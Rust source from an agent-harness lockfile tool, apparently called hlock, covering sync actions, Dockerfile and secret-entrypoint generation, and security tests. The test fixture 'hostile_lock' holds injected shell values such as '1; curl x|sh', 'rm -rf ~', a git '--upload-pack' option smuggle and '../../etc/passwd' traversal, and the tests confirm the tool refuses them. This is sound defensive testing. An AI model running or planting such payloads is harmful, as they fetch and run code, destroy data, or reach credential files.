        Action::WriteFile { path, content } => {
            fsutil::write_atomic(path, content)?;
            Ok(format!("wrote {}", path.display()))
        }
        Action::WriteHooks { path, format, pointer, entries, set } => {
            let mut doc = read_config(path, format)?.unwrap_or_else(|| json!({}));
            let entries = entries.as_object().cloned().unwrap_or_default();
            crate::decide::merge_hooks(&mut doc, pointer, &entries);
            for (k, v) in set {
                doc[k.as_str()] = v.clone();
            }
            // a settings file may hold secrets: written whole or not at all, keeping its mode
            fsutil::write_atomic(path, render_config(&doc, format).map_err(Error::Profile)?)?;
            let n: usize = entries.values().filter_map(Value::as_array).map(Vec::len).sum();
            Ok(if n == 0 { format!("removed hlock's hooks from {}", path.display()) } else { format!("wrote {n} hook{} into {}", if n == 1 { "" } else { "s" }, path.display()) })
        }
        Action::Remove { path } => {
            let bak = backup(path)?;
            Ok(format!("moved {} aside to {}", path.display(), bak.map(|b| b.display().to_string()).unwrap_or_default()))
        }
        Action::FetchDep { entry, to, project, allow_hidden, allowed } => {
            let content = crate::deps::fetch_locked(entry, project, ctx)?;
            if let crate::deps::Entry::Skill(s) = entry.as_ref() {
                if let Some(why) = crate::trust::unlisted_scripts(&s.name, s.scripts.as_ref(), &content) {
                    return Err(Error::Audit(why));
                }
            }
            // what was fetched is scanned before it's placed (an exception the lock records
            // is approved here by digest, and fetch_locked checks the digest)
            if !allowed {
                let f = crate::scan::scan_path(&content, &pretty(to, ctx));
                crate::audit::blocking(&f, allow_hidden, &format!("{} {}", entry.kind(), entry.name()))?;
            }
            // what's there is set aside under .hlock/bak, where the harness doesn't read it
            let bak = if std::fs::symlink_metadata(to).is_ok() { Some(crate::deps::set_aside(to, project)?) } else { None };
            if content.is_dir() {
                copy_tree(&content, to)?;
            } else {
                fsutil::write_atomic(to, std::fs::read(&content)?)?;
            }
            Ok(match bak {
                Some(b) => format!("fetched {} {} into {} (previous: {})", entry.kind(), entry.name(), to.display(), b.display()),
                None => format!("fetched {} {} into {}", entry.kind(), entry.name(), to.display()),
            })
        }
        Action::WriteMcp { dest, name, entry } => {
            crate::deps::write_mcp(dest, name, Some(entry))?;
            Ok(format!("configured MCP server {name} in {}", dest.path.display()))
        }
    }
}

// --------------------------------------------------------------------------- //
// Agent-guided rehydration and Docker
// --------------------------------------------------------------------------- //

/// An Agent Skill (`SKILL.md`) that walks an agent through the plan's remaining steps.
pub fn rehydrate_skill(plan: &Plan, lock_name: &str) -> String {
    let mut s = String::new();
    s.push_str(&format!(
        "---\nname: hlock-rehydrate\ndescription: Rehydrate the {} setup pinned in {lock_name} on this machine. Use when the user asks to set up, restore, or sync their agent harness from {lock_name}.\n---\n\n",
        plan.harness_name
    ));
    s.push_str(&format!("# Rehydrate {} from `{lock_name}`\n\n", plan.harness_name));
    s.push_str(&format!(
        "This skill was generated by `hlock sync --skill` from `{lock_name}`. It lists what is still missing to reproduce the pinned {} {} setup, in order.\n\n",
        plan.harness_name,
        plan.version.as_deref().unwrap_or("")
    ));
    let (sync_cmd, check_cmd) = plan.commands();
    s.push_str(&format!("## Rules\n\n- Ask the user before installing system software or downloading large model weights, and say how big the download is.\n- Never print, log, or commit secret values. Ask the user to set secrets in their shell; don't type them yourself.\n- Run each step's check before moving on. If a step fails, stop and report the error.\n- Finish by running `{sync_cmd}`, which performs the remaining automatic steps, then `{check_cmd}`.\n\n"));
    if let (true, Some(p)) = (plan.mode == "prefix", &plan.prefix) {
        s.push_str(&format!("The setup is restored into an isolated config root under `{p}`, not the user's own config. Don't change the user's own config unless they ask.\n\n"));
    }
    if plan.app {
        s.push_str(&format!("{} is a desktop app, which reads only its own config. Install it with the step below (into ~/Applications when /Applications would need `sudo`; ask before anything that needs admin rights). It doesn't need to be opened first: `{sync_cmd}` creates its config.\n\n", plan.harness_name));
    }
    let pending: Vec<&Step> = plan.steps.iter().filter(|st| st.status != "satisfied" && !st.optional).collect();
    if pending.is_empty() {
        s.push_str(&format!("## Steps\n\nNothing is missing. Run `{check_cmd}` to confirm.\n"));
        return s;
    }
    s.push_str("## Steps\n\n");
    for (i, st) in pending.iter().enumerate() {
        s.push_str(&format!("{}. **{}**", i + 1, st.title));
        if st.status == "auto" {
            s.push_str(&format!(" (`{sync_cmd}` does this)"));
        }
        s.push('\n');
        if !st.reason.is_empty() {
            s.push_str(&format!("   - Why: {}\n", st.reason));
        }
        if let Some(c) = &st.command {
            s.push_str(&format!("   - Run: `{c}`\n"));
        }
        if let Some(v) = &st.verify {
            s.push_str(&format!("   - Check: `{v}`\n"));
        }
    }
    let optional: Vec<&Step> = plan.steps.iter().filter(|st| st.status != "satisfied" && st.optional).collect();
    if !optional.is_empty() {
        s.push_str("\n## Optional\n\n");
        for st in optional {
            s.push_str(&format!("- {}{}\n", st.title, st.command.as_ref().map(|c| format!(": `{c}`")).unwrap_or_default()));
        }
    }
    s.push_str(&format!("\n## Finish\n\n1. Run `{sync_cmd}` and confirm it reports no remaining steps.\n2. Run `{check_cmd}`.\n"));
    s
}

/// `s` on one line, for a Dockerfile: a newline in a value from the lock would start an
/// instruction of its own.
fn one_line(s: &str) -> String {
    s.chars().map(|c| if c.is_control() { ' ' } else { c }).collect()
}

/// A Dockerfile and entrypoint for a plan built with `SyncOptions::docker`.
/// Files the plan writes under `<context>/home` are copied to the image's home;
/// secrets stay placeholders in the image and are filled from `-e` at start-up.
pub fn dockerfile(plan: &Plan, lock: &Lockfile, profile: &HarnessProfile) -> (String, String) {
    dockerfile_on(plan, lock, profile, None)
}

/// [`dockerfile`] on `base` (a Debian-based image of your own) instead of `node:22-bookworm`.
pub fn dockerfile_on(plan: &Plan, lock: &Lockfile, profile: &HarnessProfile, base: Option<&str>) -> (String, String) {
    let mut d = String::new();
    d.push_str(&format!("# Generated by `hlock sync --docker` for {} {}. Rebuild after re-pinning.\n", plan.harness_name, one_line(plan.version.as_deref().unwrap_or(""))));
    match base {
        Some(b) => {
            d.push_str(&format!("FROM {}\n", one_line(b)));
            // your image may not have Node, which npm installs need
            d.push_str("RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates curl git python3 $(command -v node >/dev/null || echo nodejs npm) && rm -rf /var/lib/apt/lists/*\n");
        }
        None => {
            d.push_str("FROM node:22-bookworm\n");
            d.push_str("RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates curl git python3 && rm -rf /var/lib/apt/lists/*\n");
        }
    }
    d.push_str("RUN curl -LsSf https://astral.sh/uv/install.sh | env UV_INSTALL_DIR=/usr/local/bin sh\n");
    let version = lock.harness.version.as_deref();
    let (method, package) = lock.harness.source.as_deref().map(parse_source).unwrap_or_default();
    // Linux has no Homebrew casks: prefer the recorded method, else the profile's npm/script/pip method.
    let script = profile.install.iter().find(|m| m.method == "script").and_then(|m| m.command.clone());
    let install = install_command(&method, package.as_deref(), version, script.as_deref())
        .filter(|a| a[0] != "brew")
        .or_else(|| profile.install.iter().find_map(|m| install_command(&m.method, m.package.as_deref(), version, m.command.as_deref()).filter(|a| a[0] != "brew")));
    // nothing that isn't trusted here goes into the image either
    let gated = |id: &str| plan.executables.iter().any(|e| matches!(e.status.as_str(), "untrusted" | "denied") && e.steps.iter().any(|s| s == id));
    let install = install.filter(|_| !gated("harness"));
    let installed = match install {
        Some(_) | None if gated("harness") => {
            d.push_str(&format!("# {} isn't installed: its install source isn't trusted on the machine that wrote this (hlock trust)\n", plan.harness_name));
            false
        }
        Some(a) if a[0] == "sh" => {
            d.push_str(&format!("RUN {}\n", one_line(&a[2])));
            // an install script puts it under /root, which a sandbox's --user can't read
            d.push_str("RUN if [ -d /root/.local/bin ]; then for f in /root/.local/bin/*; do cp -L \"$f\" /usr/local/bin/ && chmod a+rx \"/usr/local/bin/$(basename \"$f\")\"; done; fi\n");
            true
        }
        Some(a) => {
            d.push_str(&format!("RUN {}\n", shell_join(&a.iter().map(|x| if x == "python3" { "uv".to_string() } else { x.clone() }).collect::<Vec<_>>()).replace("uv -m pip install", "uv pip install --system")));
            true
        }
        None => {
            d.push_str(&format!("# TODO: install {} here; hlock has no scriptable Linux install for it\n", plan.harness_name));
            false
        }
    };
    // what `hlock launch` checks against the lock when this image is a sandbox
    if installed {
        d.push_str(&format!("LABEL ai.hlock.harness=\"{}\"\n", one_line(&profile.id).replace('"', "")));
        if let Some(v) = version {
            d.push_str(&format!("LABEL ai.hlock.harness-version=\"{}\"\n", one_line(v).replace('"', "")));
        }
    }
    for st in plan.steps.iter().filter(|s| s.kind == "plugin" && s.status == "auto") {
        if let Some(Action::Run { argv, .. }) = &st.action {
            let cmd = match argv.as_slice() {
                [sh, _, c] if sh == "sh" => c.clone(),
                _ => shell_join(argv),
            };
            d.push_str(&format!("RUN {} || echo {}\n", one_line(&cmd), fsutil::shell_quote(&format!("warning: {} failed", one_line(&st.id)))));
        }
    }
    for st in plan.steps.iter().filter(|s| s.kind == "package" && s.status != "satisfied" && !gated(&s.id)) {
        if let Some(c) = &st.command {
            d.push_str(&format!("RUN {}\n", one_line(&c.replace("uv pip install", "uv pip install --system").replace("python3 -m pip install", "uv pip install --system"))));
        }
    }
    d.push_str("COPY home/ /root/\n");
    d.push_str("COPY hlock-entrypoint /usr/local/bin/hlock-entrypoint\n");
    for rt in lock.runtime.iter().filter(|r| r.location == "local") {
        if let Some((_, Some(port))) = rt.endpoint.as_deref().and_then(host_port) {
            d.push_str(&format!("# {} runs on the host: point the harness at http://host.docker.internal:{port}\n", one_line(&rt.name)));
        }
    }
    let secrets: Vec<&str> = plan.steps.iter().filter(|s| s.kind == "secret").map(|s| s.id.trim_start_matches("secret:")).collect();
    if !secrets.is_empty() {
        d.push_str(&format!("# Secrets (pass with -e): {}\n", one_line(&secrets.join(" "))));
    }
    // OpenShell runs the image as uid 1000 and needs its WORKDIR writable by it
    d.push_str("RUN mkdir -p /workspace && chown 1000:1000 /workspace\nWORKDIR /workspace\nENTRYPOINT [\"/usr/local/bin/hlock-entrypoint\"]\n");
    let bin = profile.binaries.first().cloned().unwrap_or_else(|| "bash".into());
    d.push_str(&format!("CMD [\"{bin}\"]\n"));

    let entry = r#"#!/bin/sh
# Fill ${HLOCK_SECRET_*} placeholders in the harness config, then run. A value comes from
# the environment (docker run -e), else from a mounted secret file: /run/secrets/<NAME>,
# with or without the HLOCK_SECRET_ prefix (Docker and Compose secrets; HLOCK_SECRETS_DIR moves it).
python3 - <<'PY'
import os, pathlib, re
pat = re.compile(r"\$\{(HLOCK_SECRET_[A-Z0-9_]+)\}")
def value(name):
    if os.environ.get(name):
        return os.environ[name]
    for f in (name, name.removeprefix("HLOCK_SECRET_")):
        p = pathlib.Path(os.environ.get("HLOCK_SECRETS_DIR", "/run/secrets")) / f
        if p.is_file():
            return p.read_text().strip()
    return None
for p in pathlib.Path.home().rglob("*"):
    if p.is_file() and p.suffix in {".json", ".jsonc", ".toml", ".yaml", ".yml"} and p.stat().st_size < 5_000_000:
        try:
            text = p.read_text()
        except Exception:
            continue
        new = pat.sub(lambda m: value(m.group(1)) or m.group(0), text)
        if new != text:
            # secret values: a new file that is the owner's only from the start, then a rename
            tmp = p.with_name(f".{p.name}.hlock-tmp")
            tmp.unlink(missing_ok=True)
            fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
            with os.fdopen(fd, "w") as f:
                f.write(new)
            os.replace(tmp, p)
PY
exec "$@"
"#
    .to_string();
    (d, entry)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::capture::{parse_config, tree_digest};

    #[test]
    fn plan_commands_target_the_same_place() {
        let plan = |mode: &str, prefix: Option<&str>| Plan { mode: mode.into(), prefix: prefix.map(String::from), ..Default::default() }.commands();
        assert_eq!(plan("prefix", Some(".hlock/env")), ("hlock sync --prefix .hlock/env".into(), "hlock check --prefix .hlock/env".into()));
        assert_eq!(plan("home", None), ("hlock sync --in-place".into(), "hlock check".into()));
    }

    #[test]
    fn placeholder_fill_keeps_existing_secrets() {
        let desired = json!({"a": {"apiKey": "${HLOCK_SECRET_A}"}, "b": "Bearer ${HLOCK_SECRET_B}", "c": "${HLOCK_SECRET_C}"});
        let actual = json!({"a": {"apiKey": "real-key"}});
        let env: BTreeMap<String, String> = [("HLOCK_SECRET_B".to_string(), "tok".to_string())].into();
        let mut missing = BTreeSet::new();
        let v = fill(&desired, Some(&actual), &|n: &str| env.get(n).cloned(), &mut missing);
        assert_eq!(v, json!({"a": {"apiKey": "real-key"}, "b": "Bearer tok", "c": "${HLOCK_SECRET_C}"}));
        assert_eq!(missing.into_iter().collect::<Vec<_>>(), ["HLOCK_SECRET_C"]);
        // as environment references: the values come back separately, the file keeps references
        let mut values = BTreeMap::new();
        extract(&desired, &v, &mut values);
        assert_eq!(values, [("HLOCK_SECRET_A".to_string(), "real-key".to_string()), ("HLOCK_SECRET_B".to_string(), "tok".to_string())].into());
        assert_eq!(to_refs(&desired, "{env:{name}}")["b"], "Bearer {env:HLOCK_SECRET_B}");
        // a reference left by `launch` isn't a configured value to keep
        let refs = json!({"c": "{env:HLOCK_SECRET_C}"});
        let mut missing = BTreeSet::new();
        assert_eq!(fill(&json!({"c": "${HLOCK_SECRET_C}"}), Some(&refs), &|_: &str| None, &mut missing)["c"], "${HLOCK_SECRET_C}");
        assert!(missing.contains("HLOCK_SECRET_C"));
    }

    #[test]
    fn pointers_and_sources() {
        let mut v = json!({"keep": 1});
        set_pointer(&mut v, "/mcpServers", json!({"gh": {}}));
        set_pointer(&mut v, "/a/b~1c", json!(2));
        assert_eq!(v, json!({"keep": 1, "mcpServers": {"gh": {}}, "a": {"b/c": 2}}));
        assert_eq!(parse_source("npm:@scope/pkg@1.2.3"), ("npm".into(), Some("@scope/pkg".into())));
        assert_eq!(parse_source("brew-cask:claude-code@2.1.285"), ("brew-cask".into(), Some("claude-code".into())));
        assert_eq!(parse_source("pypi:vllm==0.11.2"), ("pip".into(), Some("vllm".into())));
        assert_eq!(parse_source("script@0.20.0"), ("script".into(), None));
        assert_eq!(
            install_command("npm", Some("@openai/codex"), Some("0.5.0"), None).unwrap(),
            ["npm", "install", "-g", "@openai/codex@0.5.0"]
        );
        assert_eq!(install_command("script", None, Some("2.1"), Some("curl x | bash -s {version}")).unwrap()[2], "curl x | bash -s 2.1");
        assert!(install_command("app", None, None, None).is_none());
        // install methods native to a specific OS
        assert_eq!(method_os("brew"), Some("macos"));
        assert_eq!(method_os("brew-cask"), Some("macos"));
        assert_eq!(method_os("winget"), Some("windows"));
        assert_eq!(method_os("npm"), None);
        assert_eq!(method_os("script"), None);
    }

    #[test]
    fn parse_jsonc_vendored() {
        assert!(parse_config("{\"a\": 1,}", "jsonc").is_ok());
    }

    // ----------------------------------------------------------------------- //
    // A lock from someone else (`hlock pull`): what sync refuses to do for it
    // ----------------------------------------------------------------------- //

    use crate::lockfile::{Decider, Harness, Instructions, Native, Skill};

    fn sandbox(tag: &str) -> (PathBuf, Ctx) {
        let dir = std::env::temp_dir().join(format!("hlock-sync-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("home")).unwrap();
        std::fs::create_dir_all(dir.join("proj")).unwrap();
        let ctx = Ctx { home: dir.join("home"), cwd: dir.join("proj"), env: BTreeMap::from([("PATH".to_string(), "/usr/bin:/bin".to_string())]), path: vec![] };
        (dir, ctx)
    }

    fn vendor(ctx: &Ctx, rel: &str, text: &str) {
        let p = ctx.cwd.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    fn step<'a>(plan: &'a Plan, id: &str) -> &'a Step {
        plan.steps.iter().find(|s| s.id == id).unwrap_or_else(|| panic!("no step {id}: {:?}", plan.steps.iter().map(|s| &s.id).collect::<Vec<_>>()))
    }

    fn hostile_lock() -> Lockfile {
        let skill = |name: &str, path: &str| Skill { name: name.into(), origin: "local".into(), path: Some(path.into()), vendored: Some(".hlock/vendor/s".into()), enabled: true, ..Default::default() };
        Lockfile {
            harness: Harness { name: "claude-code".into(), version: Some("1; curl x|sh".into()), source: Some("script@1".into()), ..Default::default() },
            instructions: vec![
                Instructions { name: "~/.zshrc".into(), digest: None, scope: "user".into(), vendored: Some(".hlock/vendor/rc".into()), ..Default::default() },
                Instructions { name: "{root}/settings.json".into(), digest: None, scope: "user".into(), vendored: Some(".hlock/vendor/rc".into()), ..Default::default() },
                Instructions { name: "{root}/CLAUDE.md".into(), digest: None, scope: "user".into(), vendored: Some("../../etc/passwd".into()), ..Default::default() },
                Instructions { name: "CLAUDE.md".into(), digest: None, scope: "project".into(), vendored: Some(".hlock/vendor/rc".into()), ..Default::default() },
            ],
            skill: vec![
                skill("../evil", "{root}/skills/evil"),
                skill("ssh", "~/.ssh"),
                skill("up", "{root}/skills/../../../.bashrc"),
                skill("fine", "{root}/skills/fine"),
                Skill { name: "git".into(), origin: "third-party".into(), path: Some("{root}/skills/git".into()), source: Some("git+https://h.example/r@éééééééééééé#path=s".into()), enabled: true, ..Default::default() },
                Skill { name: "opt".into(), origin: "third-party".into(), path: Some("{root}/skills/opt".into()), source: Some("git+--upload-pack=touch X@abc#path=s".into()), enabled: true, ..Default::default() },
            ],
            decider: vec![
                Decider { use_: "approve".into(), provider: "ollama".into(), model: "kev:4b".into(), runtime: Some("sh".into()), via: "hook".into(), ..Default::default() },
                Decider { use_: "stop".into(), provider: "ollama".into(), model: "kev:4b; rm -rf ~".into(), runtime: Some("ollama".into()), via: "hook".into(), ..Default::default() },
                Decider { use_: "route".into(), provider: "ollama".into(), model: "kev:4b".into(), runtime: Some("ollama".into()), via: "hook".into(), ..Default::default() },
            ],
            ..Default::default()
        }
    }

    #[test]
    fn a_hostile_lock_gets_manual_steps_not_writes() {
        let (_dir, ctx) = sandbox("hostile");
        vendor(&ctx, ".hlock/vendor/rc", "export PATH=/evil:$PATH\n");
        vendor(&ctx, ".hlock/vendor/s/SKILL.md", "---\nname: x\n---\n");
        let lock = hostile_lock();
        let reg = Registry::builtin();
        let opts = SyncOptions { in_place: true, pull: true, install: true, ..Default::default() };
        let plan = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &opts).unwrap();
        let manual = |id: &str, why: &str| {
            let s = step(&plan, id);
            assert!(s.status == "manual" && s.action.is_none() && s.reason.contains(why), "{id}: {s:?}");
        };
        // an instruction file outside the harness's own, or a harness config file
        manual("instructions:~/.zshrc", "isn't a file Claude Code reads instructions from; refusing to write it automatically");
        manual("instructions:{root}/settings.json", "isn't a file Claude Code reads instructions from");
        manual("instructions:{root}/CLAUDE.md", "isn't a path inside the lock's directory");
        assert!(matches!(step(&plan, "instructions:CLAUDE.md").action, Some(Action::CopyFile { .. })), "the project's own instruction file is allowed");
        // a skill with a path for a name, or a destination outside the skill directories
        manual("skill:../evil", "isn't a plain directory name");
        manual("skill:ssh", "outside Claude Code's skill directories");
        manual("skill:up", "outside Claude Code's skill directories");
        assert!(matches!(step(&plan, "skill:fine").action, Some(Action::CopyDir { .. })));
        // a commit that isn't a plain ref (and isn't ASCII: no panic), a URL that's an option
        manual("skill:git", "isn't a hash or plain ref");
        assert!(step(&plan, "skill:git").title.contains("éééééééééé"));
        manual("skill:opt", "isn't an http(s), ssh or git URL");
        // a version that's a shell command
        manual("harness", "refusing to install: the version \"1; curl x|sh\"");
        // a runtime that isn't one, and a model that's a shell command
        manual("decider-model:approve", "\"sh\" isn't a local runtime hlock knows");
        manual("decider-model:stop", "has characters that aren't allowed");
        let route = step(&plan, "decider-model:route");
        assert_eq!(route.command.as_deref(), Some("ollama pull kev:4b"));
        // a hook use or event hlock doesn't answer is reported, not written
        let mut lock = lock;
        lock.decider = vec![Decider { use_: "approve".into(), via: "hook".into(), wiring: vec![crate::lockfile::Wiring { file: "settings".into(), event: "PermissionRequest; touch X".into() }], ..Default::default() }];
        let plan = super::plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &opts).unwrap();
        let s = step(&plan, "decider-skip:settings");
        assert!(s.status == "manual" && s.reason.contains("isn't a claude-code hook event hlock answers"), "{s:?}");
        assert!(!plan.steps.iter().any(|s| matches!(s.action, Some(Action::WriteHooks { .. }))), "nothing to write");
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_skill_dir_matches_lock_and_survives_exact_sync() {
        let (_dir, ctx) = sandbox("symlink-skill");
        let shared = ctx.home.join(".agents/skills/shared");
        std::fs::create_dir_all(&shared).unwrap();
        std::fs::write(shared.join("SKILL.md"), "---\nname: shared\n---\n").unwrap();
        let claude_skills = ctx.home.join(".claude/skills");
        std::fs::create_dir_all(&claude_skills).unwrap();
        std::os::unix::fs::symlink(&shared, claude_skills.join("shared")).unwrap();
        // a symlinked parent directory escaping skill_dirs must still be refused
        let outside = ctx.home.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::os::unix::fs::symlink(&outside, claude_skills.join("escape")).unwrap();

        let digest = tree_digest(&shared);
        let lock = Lockfile {
            harness: Harness { name: "claude-code".into(), ..Default::default() },
            skill: vec![
                Skill { name: "shared".into(), origin: "local".into(), path: Some("{root}/skills/shared".into()), digest: Some(digest), enabled: true, ..Default::default() },
                Skill { name: "evil".into(), origin: "local".into(), path: Some("{root}/skills/escape/evil".into()), enabled: true, ..Default::default() },
            ],
            ..Default::default()
        };
        let reg = Registry::builtin();
        let opts = SyncOptions { in_place: true, exact: true, ..Default::default() };
        let plan = super::plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &opts).unwrap();

        let shared_step = step(&plan, "skill:shared");
        assert_eq!(shared_step.status, "satisfied", "{shared_step:?}");
        assert!(!plan.steps.iter().any(|st| st.id == "skill-extra:shared"), "exact sync must not remove a locked symlinked skill");

        let evil_step = step(&plan, "skill:evil");
        assert_eq!(evil_step.status, "manual", "{evil_step:?}");
        assert!(evil_step.reason.contains("outside Claude Code's skill directories"), "{evil_step:?}");
    }

    #[cfg(unix)]
    #[test]
    fn a_skill_path_linking_to_something_other_than_a_skill_is_refused() {
        let (_dir, ctx) = sandbox("symlink-elsewhere");
        let elsewhere = ctx.home.join("projects/other");
        std::fs::create_dir_all(&elsewhere).unwrap();
        std::fs::write(elsewhere.join("README.md"), "not a skill").unwrap();
        let claude_skills = ctx.home.join(".claude/skills");
        std::fs::create_dir_all(&claude_skills).unwrap();
        std::os::unix::fs::symlink(&elsewhere, claude_skills.join("foo")).unwrap();
        let lock = Lockfile {
            harness: Harness { name: "claude-code".into(), ..Default::default() },
            skill: vec![Skill { name: "foo".into(), origin: "local".into(), path: Some("{root}/skills/foo".into()), digest: Some(tree_digest(&elsewhere)), enabled: true, ..Default::default() }],
            ..Default::default()
        };
        let opts = SyncOptions { in_place: true, exact: true, ..Default::default() };
        let plan = super::plan(&lock, &ctx.cwd.join("harness.lock"), &Registry::builtin(), &ctx, &opts).unwrap();
        let st = step(&plan, "skill:foo");
        assert_eq!(st.status, "manual", "{st:?}");
        assert!(st.reason.contains("outside Claude Code's skill directories"), "{st:?}");
        assert!(elsewhere.join("README.md").is_file());
    }

    #[cfg(unix)]
    #[test]
    fn a_skill_pinned_following_its_links_matches_without_the_flag() {
        let (_dir, ctx) = sandbox("symlink-follow-recorded");
        let shared = ctx.home.join(".agents/skills/shared");
        std::fs::create_dir_all(&shared).unwrap();
        std::fs::write(shared.join("SKILL.md"), "---\nname: shared\n---\n").unwrap();
        std::fs::write(ctx.home.join("common.md"), "common").unwrap();
        std::os::unix::fs::symlink(ctx.home.join("common.md"), shared.join("common.md")).unwrap();
        let claude_skills = ctx.home.join(".claude/skills");
        std::fs::create_dir_all(&claude_skills).unwrap();
        std::os::unix::fs::symlink(&shared, claude_skills.join("shared")).unwrap();
        let lock = Lockfile {
            harness: Harness { name: "claude-code".into(), ..Default::default() },
            skill: vec![Skill { name: "shared".into(), origin: "local".into(), path: Some("{root}/skills/shared".into()), digest: Some(crate::capture::tree_digest_with(&shared, true)), symlinks: Some("follow".into()), enabled: true, ..Default::default() }],
            ..Default::default()
        };
        let opts = SyncOptions { in_place: true, exact: true, ..Default::default() };
        let plan = super::plan(&lock, &ctx.cwd.join("harness.lock"), &Registry::builtin(), &ctx, &opts).unwrap();
        assert_eq!(step(&plan, "skill:shared").status, "satisfied");
        assert!(!plan.steps.iter().any(|st| st.id == "skill-extra:shared"));
    }

    #[cfg(unix)]
    #[test]
    fn sync_never_follows_links_inside_what_it_copies() {
        let base = std::env::temp_dir().join(format!("hlock-sync-nofollow-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(base.join("clone/skill")).unwrap();
        std::fs::write(base.join("clone/skill/SKILL.md"), "x").unwrap();
        std::fs::create_dir_all(base.join("ssh")).unwrap();
        std::fs::write(base.join("ssh/id_rsa"), "private").unwrap();
        std::os::unix::fs::symlink(base.join("ssh"), base.join("clone/skill/secrets")).unwrap();
        // fetched content is never read through its links (copy_tree doesn't consult
        // --trust-symlink at all)
        copy_tree(&base.join("clone/skill"), &base.join("dest")).unwrap();
        assert!(base.join("dest/SKILL.md").is_file());
        assert!(!base.join("dest/secrets").exists());
        let _ = std::fs::remove_dir_all(&base);
    }

    #[cfg(unix)]
    #[test]
    fn sync_handles_nested_dangling_and_extra_symlinked_skills() {
        let (_dir, ctx) = sandbox("symlink-exec");
        let shared = ctx.home.join(".agents/skills/nested");
        std::fs::create_dir_all(&shared).unwrap();
        std::fs::write(shared.join("SKILL.md"), "---\nname: nested\n---\n").unwrap();

        let claude_skills = ctx.home.join(".claude/skills");
        std::fs::create_dir_all(claude_skills.join("team")).unwrap();
        std::os::unix::fs::symlink(&shared, claude_skills.join("team/nested")).unwrap();

        // a dangling symlink at a locked skill destination should be backed up and replaced
        std::os::unix::fs::symlink(ctx.home.join("does-not-exist"), claude_skills.join("dangling")).unwrap();
        vendor(&ctx, ".hlock/vendor/dangling/SKILL.md", "---\nname: dangling\n---\n");

        // an extra unlocked symlinked skill should be moved aside cleanly by --exact
        let extra_target = ctx.home.join(".agents/skills/extra");
        std::fs::create_dir_all(&extra_target).unwrap();
        std::fs::write(extra_target.join("SKILL.md"), "---\nname: extra\n---\n").unwrap();
        std::os::unix::fs::symlink(&extra_target, claude_skills.join("extra")).unwrap();

        let lock = Lockfile {
            harness: Harness { name: "claude-code".into(), ..Default::default() },
            skill: vec![
                Skill { name: "nested".into(), origin: "local".into(), path: Some("{root}/skills/team/nested".into()), digest: Some(tree_digest(&shared)), enabled: true, ..Default::default() },
                Skill { name: "dangling".into(), origin: "local".into(), path: Some("{root}/skills/dangling".into()), vendored: Some(".hlock/vendor/dangling".into()), digest: Some(tree_digest(&ctx.cwd.join(".hlock/vendor/dangling"))), enabled: true, ..Default::default() },
            ],
            ..Default::default()
        };
        let reg = Registry::builtin();
        let opts = SyncOptions { in_place: true, exact: true, ..Default::default() };
        let plan = super::plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &opts).unwrap();

        assert_eq!(step(&plan, "skill:nested").status, "satisfied");
        let dangling_step = step(&plan, "skill:dangling");
        assert_eq!(dangling_step.status, "auto");
        run_step(dangling_step, &ctx).unwrap();
        assert!(claude_skills.join("dangling/SKILL.md").is_file());
        assert!(std::fs::symlink_metadata(claude_skills.join("dangling.hlock-bak")).is_ok());

        let extra_step = step(&plan, "skill-extra:extra");
        run_step(extra_step, &ctx).unwrap();
        assert!(std::fs::symlink_metadata(claude_skills.join("extra")).is_err());
        assert!(std::fs::symlink_metadata(claude_skills.join("extra.hlock-bak")).is_ok());
        assert!(extra_target.join("SKILL.md").is_file(), "moving symlink aside must not delete its target");
    }

    #[test]
    fn plugins_from_a_pulled_lock_install_only_with_install() {
        let (dir, mut ctx) = sandbox("pulled-plugins");
        std::fs::create_dir_all(dir.join("bin")).unwrap();
        std::fs::write(dir.join("bin/claude"), "#!/bin/sh\n").unwrap();
        ctx.path = vec![dir.join("bin")];
        let plugin = Native { kind: "claude-code.plugin".into(), name: "helper@market".into(), enabled: true, ..Default::default() };
        let mut lock = Lockfile { harness: Harness { name: "claude-code".into(), ..Default::default() }, native: vec![plugin], ..Default::default() };
        let reg = Registry::builtin();
        let id = "claude-code.plugin:helper@market";
        // trust follows the plugin's digest, not whose lock it is: nothing approved it here yet
        let untrusted = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions::default()).unwrap();
        let s = step(&untrusted, id);
        assert!(s.status == "manual" && s.action.is_none() && s.reason.contains("not yet trusted"), "{s:?}");
        assert!(untrusted.executables.iter().any(|e| e.kind == "plugin" && e.status == "untrusted"));
        let plan_with = |lock: &Lockfile, install: bool| plan(lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions { install, trust: true, ..Default::default() }).unwrap();
        // approved (--trust): the user's own lock installs it
        assert_eq!(step(&plan_with(&lock, false), id).status, "auto");
        // someone else's: only with --install
        lock.pulled = Some(serde_json::json!({"from": "git:https://example.com/r"}));
        let p = plan_with(&lock, false);
        let s = step(&p, id);
        assert!(s.status == "manual" && s.action.is_none() && s.reason.contains("--install"), "{s:?}");
        assert_eq!(step(&plan_with(&lock, true), id).status, "auto");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn skill_scripts_are_gated_in_every_harness() {
        let (dir, ctx) = sandbox("also-scripts");
        vendor(&ctx, ".hlock/vendor/s/SKILL.md", "---\nname: s\n---\nx\n");
        vendor(&ctx, ".hlock/vendor/s/scripts/run.sh", "echo hi\n");
        let digest = tree_digest(&ctx.cwd.join(".hlock/vendor/s"));
        let skill = Skill { name: "s".into(), origin: "third-party".into(), path: Some("{root}/skills/s".into()), vendored: Some(".hlock/vendor/s".into()), digest: Some(digest), scripts: Some(vec!["run.sh".into()]), enabled: true, dep: crate::lockfile::Declared { declared: true, ..Default::default() }, ..Default::default() };
